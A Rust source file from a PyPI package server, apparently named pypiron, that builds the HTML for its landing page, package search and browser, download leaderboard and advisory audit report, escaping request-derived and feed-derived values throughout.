//! Human-facing HTML: the root landing page (`/`) — search box, registry
//! inventory, and server status, with a live activity panel folded in for
//! authorized readers — plus the package browser / search results (`/projects/`)
//! and per-project pages. Self-contained — inline CSS, an embedded base64 logo,
//! and a few lines of copy-button JS. No external requests, no framework, no new
//! dependency. The PEP simple-API rendering lives in [`crate::render`]; this is
//! the front door a human sees in a browser.
//!
//! Everything here is a pure `&str -> String` function so it unit-tests without
//! a running server. Anything derived from the request (the index URL is built
//! from the `Host`/`X-Forwarded-*` headers) is HTML-escaped: the page reflects
//! a client-controlled header, so it must never let it break out of its text.

use std::collections::HashMap;
use std::sync::OnceLock;

use base64::Engine;
use html_escape::{
    encode_double_quoted_attribute, encode_double_quoted_attribute_to_string, encode_text,
    encode_text_to_string,
};

use crate::advisories::Report;
use crate::coremeta::CoreMetadata;
use crate::markdown;
use crate::metrics::{Inventory, MetricsSnapshot};
use crate::names::{infer_version_from_filename, version_cmp_desc};
use crate::provenance::Provenance;
use crate::render::FileMetadata;
use crate::sidecar::Yanked;

/// Downscaled logo (110×128, ~26 KB), embedded so the page makes zero external
/// requests. The full-resolution asset stays in `docs/`.
const LOGO_PNG: &[u8] = include_bytes!("assets/pypiron-logo-128.png");

/// Multi-size favicon (16/32/48) carved from the logo, embedded so the browser's
/// automatic `/favicon.ico` request is answered from memory (and never 404s into
/// the fallback log). Regenerate from the square original with:
/// `magick dev/pypiron-logo-orig.png -background none \
///   -define icon:auto-resize=48,32,16 src/assets/favicon.ico`
pub const FAVICON_ICO: &[u8] = include_bytes!("assets/favicon.ico");

/// The logo as a `data:` URI, base64-encoded once on first use.
fn logo_data_uri() -> &'static str {
    static URI: OnceLock<String> = OnceLock::new();
    URI.get_or_init(|| {
        let b64 = base64::engine::general_purpose::STANDARD.encode(LOGO_PNG);
        format!("data:image/png;base64,{b64}")
    })
}

/// The logo `<img>` wrapped in a link to this server's root. Static markup (no
/// request data).
fn logo_link() -> String {
    format!(
        "<a class=\"logo-link\" href=\"/\">\
<img class=\"logo\" src=\"{logo}\" width=\"110\" height=\"128\" alt=\"pypiron logo\"></a>",
        logo = logo_data_uri(),
    )
}

/// The page footer: the pypiron wordmark linking to its PyPI project page, plus
/// the running version. Opens in a new tab so it doesn't leave the server's UI.
fn version_footer(version: &str) -> String {
    format!(
        "<p class=\"ver\"><a href=\"https://pypi.org/project/pypiron/\" \
target=\"_blank\" rel=\"noopener noreferrer\">pypiron</a> v{}</p>",
        encode_text(version),
    )
}

/// A copyable command/URL field, pypi.org-style: the text in a bordered field
/// with the copy button attached on its right edge, no label. Sizes to its
/// content and scrolls horizontally rather than overflowing. `text` is escaped.
fn copy_field(text: &str, extra_class: &str, aria: &str) -> String {
    format!(
        "<div class=\"install{extra_class}\"><code>{text}</code>\
<button class=\"copy\" type=\"button\" aria-label=\"{aria}\">Copy</button></div>",
        extra_class = if extra_class.is_empty() {
            String::new()
        } else {
            format!(" {extra_class}")
        },
        text = encode_text(text),
        aria = encode_text(aria),
    )
}

/// Request-derived context shared by both pages.
pub struct PageContext {
    /// `scheme://host`, no trailing slash, built from the request headers.
    pub base_url: String,
    pub version: &'static str,
    pub proxy_enabled: bool,
    /// Artifact delivery mode label (`auto`/`redirect`/`stream`).
    pub delivery: &'static str,
    /// Whether a read credential is configured (reads are gated).
    pub reads_authenticated: bool,
    /// Whether writes are fenced due to a runtime bucket topology mismatch.
    pub writes_fenced: bool,
    /// Seconds since process start, for the homepage uptime readout.
    pub uptime_secs: u64,
}

/// Live counters for the homepage's activity panel. Only built (and only
/// rendered) for an authorized reader, so the public front door never leaks
/// traffic stats or client project-tag names.
pub struct DashboardData<'a> {
    pub snapshot: &'a MetricsSnapshot,
    pub cache_hits: u64,
    pub cache_misses: u64,
    /// Most-downloaded packages over the last 30 days (all nodes), busiest first,
    /// from the S3-backed counter store. Drives the "Most Downloaded Packages"
    /// panel; empty (no traffic, or `--download-stats=false`) renders nothing.
    pub top_downloads: &'a [(String, u64)],
}

/// One row of the per-package advisory panel (rung 8): an advisory affecting one
/// hosted version of the package on the project page. `blocked` marks a `MAL-*`
/// match — what the byte gate 403s; a vulnerability is informational.
pub struct AdvisoryPanelRow {
    pub version: String,
    pub id: String,
    pub severity: String,
    pub fixed_in: Vec<String>,
    pub blocked: bool,
}

const PAGE_CSS: &str = "\
/* pypiron color scheme — iron & rust, after the logo: warm rust-orange accent\
   on warm steel/charcoal neutrals. Shared by every page and our docs. Tokens:\
   --bg content surface, --header the banner band (distinct from content),\
   --accent rust (links/buttons), --accent-ink a darker rust for hover. */\
:root{color-scheme:light dark;--bg:#faf7f4;--header:#efe7df;--fg:#211b17;--muted:#7c7269;--card:#fff;--border:#e7ddd3;--accent:#bf5a2e;--accent-ink:#a04a24;--code:#f3ece4;--bar:#bf5a2e;--track:#ece2d8}\
@media(prefers-color-scheme:dark){:root{--bg:#15110e;--header:#1f1813;--fg:#ece5dd;--muted:#a59a8f;--card:#1c1713;--border:#352c24;--accent:#e07b45;--accent-ink:#ef9460;--code:#1f1813;--bar:#e07b45;--track:#2c241d}}\
*{box-sizing:border-box}\
body{margin:0;min-height:100vh;background:var(--bg);color:var(--fg);font:15px/1.55 ui-sans-serif,system-ui,-apple-system,\"Segoe UI\",Roboto,sans-serif;display:flex;flex-direction:column;align-items:center}\
main{width:100%;max-width:720px;padding:52px 24px 72px}\
a{color:var(--accent);text-decoration:none}a:hover{text-decoration:underline}\
.hero{text-align:center;margin-bottom:36px}\
.logo{height:104px;width:auto}\
.logo-link{display:inline-flex;line-height:0}\
.hero.compact .logo{height:56px}\
h1{margin:14px 0 4px;font-size:30px;letter-spacing:-.02em}\
.tag{margin:0;color:var(--muted)}\
.inv{display:flex;flex-wrap:wrap;justify-content:center;gap:14px 30px;margin:0 0 30px;color:var(--muted);font-size:14px}\
.inv b{color:var(--fg);font-size:21px;font-weight:650;margin-right:7px;letter-spacing:-.01em}\
.snip-h{display:flex;align-items:center;justify-content:space-between;margin-bottom:6px}\
.snip-label{font-size:12px;font-weight:600;letter-spacing:.03em;text-transform:uppercase;color:var(--muted)}\
.copy{font:inherit;font-size:12px;cursor:pointer;border:1px solid var(--border);background:var(--card);color:var(--muted);border-radius:6px;padding:2px 10px}\
.copy:hover{color:var(--fg)}\
.copy.ok{color:#16a34a;border-color:#16a34a}\
pre{margin:0;background:var(--code);border:1px solid var(--border);border-radius:8px;padding:12px 14px;overflow-x:auto}\
code{font:13px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}\
.caps{margin:28px 0 0;color:var(--muted);font-size:14px;text-align:center}\
.caps b{color:var(--fg);font-weight:600}\
.note{margin:14px 0 0;padding:10px 14px;background:var(--code);border:1px solid var(--border);border-radius:8px;font-size:13px;color:var(--muted)}\
.note code{color:var(--fg)}\
.links{margin-top:30px;text-align:center;color:var(--muted)}\
.ver{margin-top:8px;text-align:center;color:var(--muted);font-size:13px}\
.stats{display:grid;grid-template-columns:repeat(2,1fr);gap:14px;margin:8px 0 30px}\
@media(min-width:560px){.stats{grid-template-columns:repeat(3,1fr)}}\
.stat{background:var(--card);border:1px solid var(--border);border-radius:10px;padding:16px}\
.stat .num{font-size:26px;font-weight:650;letter-spacing:-.01em}\
.stat .lbl{margin-top:2px;color:var(--muted);font-size:12px}\
.chart{margin:22px 0}\
.chart h2{font-size:14px;text-transform:uppercase;letter-spacing:.03em;color:var(--muted);margin:0 0 6px}\
.bars{display:block;font-family:ui-sans-serif,system-ui,sans-serif}\
.bars .bl{fill:var(--fg);font-size:13px}\
.bars .bv{fill:var(--muted);font-size:13px}\
.bars .track{fill:var(--track)}\
.bars .bar{fill:var(--bar)}\
.empty{color:var(--muted);font-size:14px;font-style:italic}\
.activity{margin-top:44px;border-top:1px solid var(--border);padding-top:24px}\
.activity .cap{margin:0 0 16px;color:var(--muted);font-size:13px;text-align:center}\
.chart-more{margin:8px 0 0;text-align:center;font-size:14px}\
table.dlboard{width:100%;border-collapse:collapse;font-size:14px;margin:8px 0 0}\
table.dlboard th{text-align:left;color:var(--muted);font-weight:600;border-bottom:1px solid var(--border);padding:7px 10px}\
table.dlboard td{border-bottom:1px solid var(--border);padding:7px 10px;word-break:break-word}\
table.dlboard td.rank{color:var(--muted);width:3em;text-align:right;font-variant-numeric:tabular-nums}\
table.dlboard td.count{text-align:right;white-space:nowrap;font-variant-numeric:tabular-nums}\
table.dlboard.audit td{vertical-align:top}\
table.dlboard.audit code{font-size:12px}\
/* Advisory badges: a filled rust pill for a blocked (MAL) match, muted text\
   otherwise. Shared by the /audit table and the project page's sidebar panel. */\
.aud-blocked{display:inline-block;color:#fff;background:var(--accent);border-radius:5px;padding:0 7px;font-size:12px;white-space:nowrap}\
.aud-ok{color:var(--muted);font-size:12px}\
.aud-list li{margin:7px 0}\
.aud-meta{display:block;color:var(--muted);font-size:12px;margin-top:1px}\
main.wide{max-width:1000px}\
/* The project page drops main's top padding because its full-width header band\
   already supplies it; the (bandless) landing page keeps its padding. */\
.phead-band+main,.psummary+main{padding-top:0}\
.top .home{font:inherit;font-size:20px;font-weight:650;letter-spacing:-.02em;color:var(--fg)}\
.top .home:hover{text-decoration:none}\
/* Header band: spans the full window width (a distinct background from the\
   content), while its inner column stays aligned with the centered page body. */\
.phead-band{width:100%;background:var(--header);border-bottom:1px solid var(--border)}\
.phead-in{max-width:1000px;margin:0 auto;padding:22px 24px 24px}\
.phead-band .top{margin-bottom:18px}\
.phead{display:flex;flex-wrap:wrap;align-items:flex-end;justify-content:space-between;gap:10px 36px;margin:0}\
.phead-main{flex:1;min-width:240px}\
.phead-name{margin:0;font-size:30px;letter-spacing:-.02em;word-break:break-word}\
.phead-name .pver{color:var(--muted);font-weight:500}\
.phead-install{margin:16px 0 0;max-width:100%}\
.phead-right{flex:none;text-align:right}\
.phead-date{margin:0;color:var(--muted);font-size:13px}\
/* Install field: command + attached copy button as one bordered pill, sized to\
   its content; the command scrolls horizontally rather than overflowing. */\
.install{display:inline-flex;max-width:100%;align-items:stretch;border:1px solid var(--border);border-radius:8px;background:var(--card);vertical-align:top}\
.install code{padding:9px 13px;overflow-x:auto;white-space:nowrap;border-radius:8px 0 0 8px}\
.install .copy{flex:none;border:0;border-left:1px solid var(--border);border-radius:0 8px 8px 0;padding:0 14px;font-size:12px}\
.psummary{width:100%;background:var(--card);border-bottom:1px solid var(--border)}\
.psummary-in{max-width:1000px;margin:0 auto;padding:15px 24px}\
.psummary-in p{margin:0;color:var(--fg);font-size:16px}\
.pcols{display:grid;gap:34px;margin-top:30px}\
.pcontent{order:1}.pmeta{order:2}\
@media(min-width:760px){.pcols{grid-template-columns:230px minmax(0,1fr)}.pcontent,.pmeta{order:0}}\
.pmeta h2,.tabpanel>h2,.snip-label{font-size:12px;font-weight:600;letter-spacing:.03em;text-transform:uppercase;color:var(--muted)}\
.pmeta>div,.pmeta>section{margin-bottom:22px}\
.pmeta h2{margin:0 0 6px}\
.pmeta .vals{list-style:none;margin:0;padding:0}\
.pmeta .vals li{margin:2px 0;word-break:break-word}\
.pmeta .pill{font-size:13px}\
.pmeta .tablink.active{color:var(--fg);font-weight:600}\
.sb-dl{margin:0}\
.sb-dl dt{font-size:11px;text-transform:uppercase;letter-spacing:.03em;color:var(--muted);margin-top:9px}\
.sb-dl dd{margin:1px 0 0;font-size:13px;word-break:break-word}\
.sb-note{margin:8px 0 0;font-size:11px;line-height:1.45;color:var(--muted)}\
.sb-bound{margin:8px 0 0;font-size:12px;line-height:1.45;color:#16a34a}\
.sb-verified{margin:8px 0 0;font-size:12px;line-height:1.45;color:#16a34a;font-weight:600}\
.sb-authored{border-left:2px solid var(--border);padding-left:13px;margin-left:1px}\
.sb-authored-head{margin-bottom:14px}\
.tabpanel{margin:0 0 26px}\
.tabpanel>h2{margin:0 0 12px}\
.js-tabs .tabpanel{display:none}\
.js-tabs .tabpanel.active{display:block}\
.releases{list-style:none;margin:0;padding:0}\
.releases li{display:flex;flex-wrap:wrap;align-items:baseline;gap:6px 10px;padding:9px 0;border-bottom:1px solid var(--border)}\
.releases a{font-weight:500}\
.release.current a{font-weight:700}\
.rel-badge{font-size:11px;color:var(--accent);border:1px solid var(--accent);border-radius:5px;padding:0 6px}\
.rel-meta{margin-left:auto;color:var(--muted);font-size:12px}\
.readme{white-space:pre-wrap;word-wrap:break-word;max-height:560px;overflow:auto}\
.readme-md{font-size:15px;line-height:1.65;overflow-wrap:anywhere}\
.readme-md>:first-child{margin-top:0}\
.readme-md h1{font-size:25px}\
.readme-md h2{font-size:20px;text-transform:none;letter-spacing:-.01em;color:var(--fg);border-bottom:1px solid var(--border);padding-bottom:5px;margin:26px 0 12px}\
.readme-md h3{font-size:16px;text-transform:none;letter-spacing:normal;color:var(--fg);margin:20px 0 8px}\
.readme-md code{background:var(--code);padding:1px 5px;border-radius:4px;font-size:.92em}\
.readme-md pre{margin:14px 0}\
.readme-md pre code{background:none;padding:0}\
.readme-md img{max-width:100%;height:auto}\
.readme-md a{color:var(--accent)}\
.readme-md blockquote{margin:14px 0;padding:2px 14px;border-left:3px solid var(--border);color:var(--muted)}\
.readme-md table{border-collapse:collapse;margin:14px 0;font-size:14px}\
.readme-md th,.readme-md td{border:1px solid var(--border);padding:5px 10px;text-align:left}\
.files h2{margin:0 0 8px}\
table.files-t{width:100%;border-collapse:collapse;font-size:13px}\
table.files-t th{text-align:left;color:var(--muted);font-weight:600;border-bottom:1px solid var(--border);padding:6px 8px}\
table.files-t td{border-bottom:1px solid var(--border);padding:6px 8px;vertical-align:top}\
.yank{color:#b91c1c;font-weight:600}\
.muted-s{color:var(--muted);font-size:13px}\
.filter{width:100%;font:inherit;padding:9px 12px;margin:0 0 18px;background:var(--card);color:var(--fg);border:1px solid var(--border);border-radius:8px}\
.pkglist{list-style:none;margin:0;padding:0;columns:3 200px;column-gap:24px}\
.pkglist li{break-inside:avoid;padding:3px 0}\
.top{display:flex;align-items:center;justify-content:space-between;gap:16px 24px;flex-wrap:wrap;margin-bottom:34px}\
.brand{display:flex;align-items:center;gap:14px;min-width:0}\
.brand .logo{height:52px;width:auto}\
.brand h1{margin:0;font-size:23px;letter-spacing:-.02em}\
.brand .tag{margin:2px 0 0;font-size:13px}\
.idxbox{margin-left:auto;max-width:min(100%,300px)}\
.idxbox code{padding:5px 9px;font-size:11px}\
.idxbox .copy{padding:0 9px;font-size:11px}\
.search{display:flex;gap:10px;margin:8px 0 12px}\
.search-input{flex:1;min-width:0;font:inherit;font-size:17px;padding:14px 18px;background:var(--card);color:var(--fg);border:1px solid var(--border);border-radius:10px}\
.search-input:focus{outline:2px solid var(--accent);outline-offset:1px;border-color:var(--accent)}\
.search-btn{font:inherit;font-weight:600;cursor:pointer;color:#fff;background:var(--accent);border:1px solid var(--accent);border-radius:10px;padding:0 22px}\
.search-btn:hover{filter:brightness(1.06)}\
.browse{margin:0 0 30px;text-align:center;font-size:14px}\
.cfg{margin-top:40px;border-top:1px solid var(--border);padding-top:22px}\
.section-label{margin:0 0 10px;font-size:12px;font-weight:600;letter-spacing:.06em;text-transform:uppercase;color:var(--muted);text-align:center}\
.status{display:flex;flex-wrap:wrap;justify-content:center;gap:8px 22px;margin:0;color:var(--muted);font-size:13px}\
.status b{color:var(--fg);font-weight:600}\
.tip{position:relative;cursor:help}\
.tip:hover::after{content:attr(data-tip);position:absolute;left:50%;bottom:calc(100% + 9px);transform:translateX(-50%);width:max-content;max-width:230px;padding:8px 11px;border-radius:7px;background:var(--card);color:var(--fg);border:1px solid var(--border);box-shadow:0 8px 24px rgba(0,0,0,.18);font-size:12px;font-weight:400;line-height:1.45;letter-spacing:normal;text-transform:none;text-align:left;white-space:normal;z-index:20;pointer-events:none}\
.tip:hover::before{content:'';position:absolute;left:50%;bottom:calc(100% + 4px);transform:translateX(-50%);border:5px solid transparent;border-top-color:var(--border);z-index:20}";

/// Copy-to-clipboard wiring for the landing page's snippet blocks. Tiny and
/// dependency-free; the page is fully readable without it.
const COPY_JS: &str = "<script>\
document.querySelectorAll('.copy').forEach(function(b){b.addEventListener('click',function(){\
var box=b.closest('.install')||b.closest('.snip');if(!box)return;\
var c=box.querySelector('code').innerText;\
navigator.clipboard.writeText(c).then(function(){var o=b.textContent;b.textContent='Copied';b.classList.add('ok');\
setTimeout(function(){b.textContent=o;b.classList.remove('ok')},1200)})})});\
</script>";

/// Tab switcher for the project page's Navigation. Progressive enhancement: with
/// JS off, every panel is plain markup and stays visible (the links act as
/// in-page anchors); with JS on, the panels become tabs. Targets `.ptabs` so it
/// never touches another page.
const TABS_JS: &str = "<script>\
(function(){var root=document.querySelector('.ptabs');if(!root)return;\
var links=root.querySelectorAll('.tablink');var panels=root.querySelectorAll('.tabpanel');\
if(!panels.length)return;root.classList.add('js-tabs');\
function show(id){var ok=false;panels.forEach(function(p){var on=p.id===id;p.classList.toggle('active',on);ok=ok||on;});\
links.forEach(function(l){l.classList.toggle('active',l.getAttribute('data-tab')===id);});return ok;}\
if(!show((location.hash||'').slice(1)))show(panels[0].id);\
links.forEach(function(l){l.addEventListener('click',function(e){e.preventDefault();var id=l.getAttribute('data-tab');\
show(id);history.replaceState(null,'',l.getAttribute('href'));});});})();\
</script>";

/// Live filter for the package browser. Progressive enhancement — the full list
/// is server-rendered, so the page works fine with JS disabled.
const FILTER_JS: &str = "<script>\
(function(){var f=document.querySelector('.filter');if(!f)return;\
var items=Array.prototype.slice.call(document.querySelectorAll('.pkglist>li'));\
f.addEventListener('input',function(){var q=f.value.toLowerCase();\
items.forEach(function(li){li.style.display=li.textContent.toLowerCase().indexOf(q)>=0?'':'none'})})})();\
</script>";

/// Wrap a page body in the shared document shell. `banner`, if non-empty, is a
/// full-window-width section rendered *before* the centered `<main>` (the
/// project page's header band); `wide` widens the content column.
fn shell(title: &str, banner: &str, body: &str, copy_js: bool, wide: bool) -> String {
    format!(
        "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\">\
<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\
<meta name=\"referrer\" content=\"no-referrer\">\
<link rel=\"icon\" href=\"/favicon.ico\" sizes=\"any\">\
<title>{title}</title><style>{PAGE_CSS}</style></head><body>{banner}<main{cls}>{body}</main>{js}</body></html>",
        title = encode_text(title),
        cls = if wide { " class=\"wide\"" } else { "" },
        js = if copy_js { COPY_JS } else { "" },
    )
}

/// The page a browser gets when a human URL can't be answered: what went wrong
/// and a way onward, instead of a blank page. `message` and `back_label` are
/// escaped here; `back_href` is the caller's own path.
pub fn error_html(status: &str, message: &str, back_href: &str, back_label: &str) -> String {
    let body = format!(
        "{logo}<h1>{status}</h1><p>{message}</p><p><a href=\"{href}\">{label}</a></p>",
        logo = logo_link(),
        status = encode_text(status),
        message = encode_text(message),
        href = encode_double_quoted_attribute(back_href),
        label = encode_text(back_label),
    );
    shell(status, "", &body, false, false)
}

/// The registry-size row: projects · releases · files · bytes stored. Public
/// (counts and total size only, no names), measured by the last sweep.
fn inventory_row(inv: &Inventory) -> String {
    format!(
        "<section class=\"inv\">\
<span><b>{projects}</b> projects</span>\
<span><b>{releases}</b> releases</span>\
<span><b>{files}</b> files</span>\
<span><b>{size}</b> stored</span></section>",
        projects = group_thousands(inv.projects),
        releases = group_thousands(inv.releases),
        files = group_thousands(inv.files),
        size = human_size(inv.bytes),
    )
}

/// The root landing page: a search box front and center (the package browser
/// at `/projects/` is the results page), then the registry inventory and server
/// status. The one index URL a client needs sits top-right, de-emphasized but
/// copyable. `inventory` (registry size, public) renders when a sweep has
/// measured it. When `dash` is present (the viewer is an authorized reader) the
/// live activity panel folds in below; otherwise the front door leaks no stats.
pub fn landing_html(
    ctx: &PageContext,
    inventory: Option<&Inventory>,
    dash: Option<&DashboardData>,
) -> String {
    let index_url = format!("{}/simple/", ctx.base_url);
    // Top-right: the one index URL in a copy field (same style as `uv add`). The
    // command-box copy button reads the text from the DOM, so the request-derived
    // URL never rides in an attribute.
    let index_copy = copy_field(&index_url, "idxbox", "Copy index URL");

    let inv = inventory.map(inventory_row).unwrap_or_default();
    let status = server_status(ctx);
    let note = if ctx.reads_authenticated {
        "<p class=\"note\">🔒 Reads require a credential — embed it in the index URL \
(<code>https://user:pass@host/simple/</code>) or your client's keyring.</p>"
    } else {
        ""
    };

    // For an authorized reader: the download leaderboard (the marquee) leads,
    // then this node's live request metrics. Public viewers see neither.
    let activity = dash
        .map(|d| {
            format!(
                "{}{}",
                most_downloaded_section(d.top_downloads),
                metrics_section(d)
            )
        })
        .unwrap_or_default();

    let body = format!(
        "<header class=\"top\"><div class=\"brand\">\
{logo}\
<div class=\"brand-txt\"><h1>pypiron</h1>\
<p class=\"tag\">An ultra-fast PyPI server written in Rust.</p></div></div>{index_copy}</header>\
<form class=\"search\" method=\"get\" action=\"/projects/\" role=\"search\">\
<input class=\"search-input\" type=\"search\" name=\"q\" placeholder=\"Search packages…\" \
aria-label=\"Search packages\" autocomplete=\"off\" autofocus>\
<button class=\"search-btn\" type=\"submit\">Search</button></form>\
<p class=\"browse\"><a href=\"/projects/\">Browse all packages →</a></p>\
{inv}{status}{note}{activity}\
<nav class=\"links\"><a href=\"/health\">Health</a> · <a href=\"/metrics\">Metrics</a></nav>\
{footer}",
        logo = logo_link(),
        footer = version_footer(ctx.version),
    );
    shell("pypiron", "", &body, true, true)
}

/// The labelled configuration section: posture settings (proxy, delivery,
/// reads) plus uptime, each carrying a hover tooltip that explains it. Public —
/// these are deployment facts, not traffic stats. The `data-tip` strings are
/// static (no request data), so they go straight into the attribute.
fn server_status(ctx: &PageContext) -> String {
    let fenced = if ctx.writes_fenced {
        "<p class=\"hint\"><strong>Writes are fenced</strong> due to a bucket topology mismatch; reads continue normally.</p>"
    } else {
        ""
    };
    format!(
        "<section class=\"cfg\"><h2 class=\"section-label\">Configuration</h2>\
<div class=\"status\">\
<span class=\"tip\" data-tip=\"On-demand mirroring of an upstream index. When on, packages not hosted here are fetched and cached from upstream on first request.\">proxy <b>{proxy}</b></span>\
<span class=\"tip\" data-tip=\"How package files reach clients: stream the bytes through this node, redirect to object storage, or auto (per client).\">delivery <b>{delivery}</b></span>\
<span class=\"tip\" data-tip=\"Whether downloading packages requires a credential. public: open to anyone. authenticated: a read credential is required.\">reads <b>{reads}</b></span>\
<span class=\"tip\" data-tip=\"Time since this server process started.\">uptime <b>{uptime}</b></span>\
</div>{fenced}</section>",
        proxy = if ctx.proxy_enabled { "on" } else { "off" },
        delivery = encode_text(ctx.delivery),
        reads = if ctx.reads_authenticated {
            "authenticated"
        } else {
            "public"
        },
        uptime = human_duration(ctx.uptime_secs),
    )
}

/// Seconds as a compact uptime (`5d 3h`, `12m 4s`). The two coarsest nonzero
/// units, coarsest first — boring, no dependency.
fn human_duration(secs: u64) -> String {
    let (d, h, m, s) = (
        secs / 86400,
        (secs % 86400) / 3600,
        (secs % 3600) / 60,
        secs % 60,
    );
    if d > 0 {
        format!("{d}d {h}h")
    } else if h > 0 {
        format!("{h}h {m}m")
    } else if m > 0 {
        format!("{m}m {s}s")
    } else {
        format!("{s}s")
    }
}

/// The human package browser (`/projects/`) — and the search results page. Lists
/// hosted packages, each linked to its project page, behind a search box that
/// doubles as a live client-side filter. `packages` must be sorted; a non-empty
/// `query` narrows the list to case-insensitive substring matches server-side
/// (so a result page stays small even on a large mirror) and pre-fills the box.
pub fn projects_html(ctx: &PageContext, packages: &[String], query: &str) -> String {
    let q = query.trim();
    let matches: Vec<&String> = if q.is_empty() {
        packages.iter().collect()
    } else {
        let needle = q.to_lowercase();
        packages
            .iter()
            .filter(|p| {
                // Normalized PEP 503 names are already ASCII lowercase; avoid
                // allocating a lowercase String per package on the common path.
                if p.bytes().all(|b| !b.is_ascii_uppercase()) {
                    p.contains(&needle)
                } else {
                    p.to_lowercase().contains(&needle)
                }
            })
            .collect()
    };
    let count = matches.len();

    // The search box submits to this same page (no-JS fallback) while the live
    // filter narrows the rendered list client-side. Pre-filled with the query.
    let search = format!(
        "<form class=\"searchform\" method=\"get\" action=\"/projects/\" role=\"search\">\
<input class=\"filter\" type=\"search\" name=\"q\" value=\"{q}\" placeholder=\"Search packages…\" \
aria-label=\"Search packages\" autocomplete=\"off\" autofocus></form>",
        q = encode_double_quoted_attribute(q),
    );

    let list = if !matches.is_empty() {
        // Write straight into one pre-allocated buffer (matching pep503_global_html)
        // so large mirrors avoid allocating a format! String per package.
        let mut out = String::with_capacity(search.len() + 26 + count * 64);
        out.push_str(&search);
        out.push_str("<ul class=\"pkglist\">");
        for p in &matches {
            out.push_str("<li><a href=\"/project/");
            encode_double_quoted_attribute_to_string(p, &mut out);
            out.push_str("/\">");
            encode_text_to_string(p, &mut out);
            out.push_str("</a></li>");
        }
        out.push_str("</ul>");
        out
    } else if q.is_empty() {
        "<p class=\"empty\">No packages hosted yet.</p>".to_string()
    } else {
        format!(
            "{search}<p class=\"empty\">No packages match “{q}”.</p>",
            q = encode_text(q),
        )
    };

    let tag = if q.is_empty() {
        format!("{count} hosted")
    } else {
        format!("{count} matching “{}”", encode_text(q))
    };

    let body = format!(
        "<header class=\"hero compact\">{logo}<h1>Packages</h1><p class=\"tag\">{tag}</p></header>{list}\
<nav class=\"links\"><a href=\"/\">← Home</a> · <a href=\"/simple/\">Simple index</a></nav>\
{footer}{FILTER_JS}",
        logo = logo_link(),
        footer = version_footer(ctx.version),
    );
    shell("pypiron · packages", "", &body, false, false)
}

/// The download leaderboard (`/downloads/`): the most-downloaded packages over
/// the last 30 days (all nodes), each linked to its project page. `top` is
/// pre-ranked busiest first and pre-capped (top 500). Read-only and gated by read
/// auth like the dashboard, so it never enumerates private names publicly.
pub fn downloads_html(ctx: &PageContext, top: &[(String, u64)]) -> String {
    let body_inner = if top.is_empty() {
        "<p class=\"empty\">No downloads recorded yet.</p>".to_string()
    } else {
        let rows: String = top
            .iter()
            .enumerate()
            .map(|(i, (pkg, count))| {
                format!(
                    "<tr><td class=\"rank\">{rank}</td>\
<td><a href=\"/project/{href}/\">{name}</a></td>\
<td class=\"count\">{count}</td></tr>",
                    rank = i + 1,
                    href = encode_double_quoted_attribute(pkg),
                    name = encode_text(pkg),
                    count = group_thousands(*count),
                )
            })
            .collect();
        format!(
            "<table class=\"dlboard\">\
<thead><tr><th class=\"rank\">#</th><th>Package</th><th class=\"count\">Downloads</th></tr></thead>\
<tbody>{rows}</tbody></table>",
        )
    };

    let tag = format!(
        "{} package{} · last 30 days",
        group_thousands(top.len() as u64),
        if top.len() == 1 { "" } else { "s" },
    );
    let body = format!(
        "<header class=\"hero compact\">{logo}<h1>Most Downloaded Packages</h1>\
<p class=\"tag\">{tag}</p></header>{body_inner}\
<nav class=\"links\"><a href=\"/\">← Home</a> · <a href=\"/projects/\">Browse all packages</a></nav>\
{footer}",
        logo = logo_link(),
        footer = version_footer(ctx.version),
    );
    shell("pypiron · downloads", "", &body, false, false)
}

/// The org audit report (`/audit`, admin-gated): the ranked list of hosted
/// (package, version) rows a known advisory affects, each linked to its project
/// page. `report` is the stored report parsed, or `None` when none has been
/// materialized yet — then `absent_note` renders as a banner and the table is
/// empty. Every interpolated string (advisory ids, versions, package names) is
/// escaped: advisory data is external feed input.
pub fn audit_html(ctx: &PageContext, report: Option<&Report>, absent_note: &str) -> String {
    let rows = report.map(|r| r.rows.as_slice()).unwrap_or(&[]);
    let banner = if report.is_none() {
        format!("<p class=\"note\">{}</p>", encode_text(absent_note))
    } else if rows.is_empty() {
        "<p class=\"empty\">No hosted package matches a known advisory.</p>".to_string()
    } else {
        String::new()
    };
    let table = if rows.is_empty() {
        String::new()
    } else {
        let body: String = rows
            .iter()
            .map(|row| {
                let ids = row
                    .advisories
                    .iter()
                    .map(|id| encode_text(id).to_string())
                    .collect::<Vec<_>>()
                    .join(", ");
                let fixed = if row.fixed_in.is_empty() {
                    "—".to_string()
                } else {
                    encode_text(&row.fixed_in.join(", ")).to_string()
                };
                let status = if row.blocked {
                    "<span class=\"aud-blocked\">blocked</span>"
                } else {
                    "<span class=\"aud-ok\">advisory</span>"
                };
                format!(
                    "<tr><td><a href=\"/project/{href}/\">{name}</a></td>\
<td>{version}</td><td>{ids}</td><td>{severity}</td><td>{fixed}</td>\
<td class=\"count\">{downloads}</td><td>{status}</td></tr>",
                    href = encode_double_quoted_attribute(&row.package),
                    name = encode_text(&row.package),
                    version = encode_text(&row.version),
                    severity = encode_text(&row.severity),
                    downloads = group_thousands(row.downloads_30d),
                )
            })
            .collect();
        format!(
            "<table class=\"dlboard audit\">\
<thead><tr><th>Package</th><th>Version</th><th>Advisories</th><th>Severity</th>\
<th>Fixed in</th><th class=\"count\">Downloads</th><th>Status</th></tr></thead>\
<tbody>{body}</tbody></table>",
        )
    };
    let count = rows.len();
    let tag = format!(
        "{} affected release{} · ranked by 30-day downloads",
        group_thousands(count as u64),
        if count == 1 { "" } else { "s" },
    );
    let body = format!(
        "<header class=\"hero compact\">{logo}<h1>Advisory Audit</h1>\
<p class=\"tag\">{tag}</p></header>{banner}{table}\
<nav class=\"links\"><a href=\"/\">← Home</a> · <a href=\"/projects/\">Browse all packages</a></nav>\
{footer}",
        logo = logo_link(),
        footer = version_footer(ctx.version),
    );
    shell("pypiron · audit", "", &body, false, false)
}

/// A version is safe to interpolate into the copy-and-run install command only
/// when its spelling carries no shell metacharacters *and* it is a real PEP 440
/// version. The charset gate is the security guarantee — every shell-dangerous
/// byte (`;` `|` `&` `$` `` ` `` `(` `)` `<` `>` `*` `?` quotes, whitespace,
/// newline) is excluded, so the value can only ever be one literal argument. The
/// PEP 440 parse then ensures we pin only genuine versions, never charset-clean
/// junk. Epoch (`!`) is deliberately not in the charset: it is vanishingly rare
/// and is history-expansion in an interactive shell, so such a version drops the
/// pin rather than pinning `foo==1!2.0`.
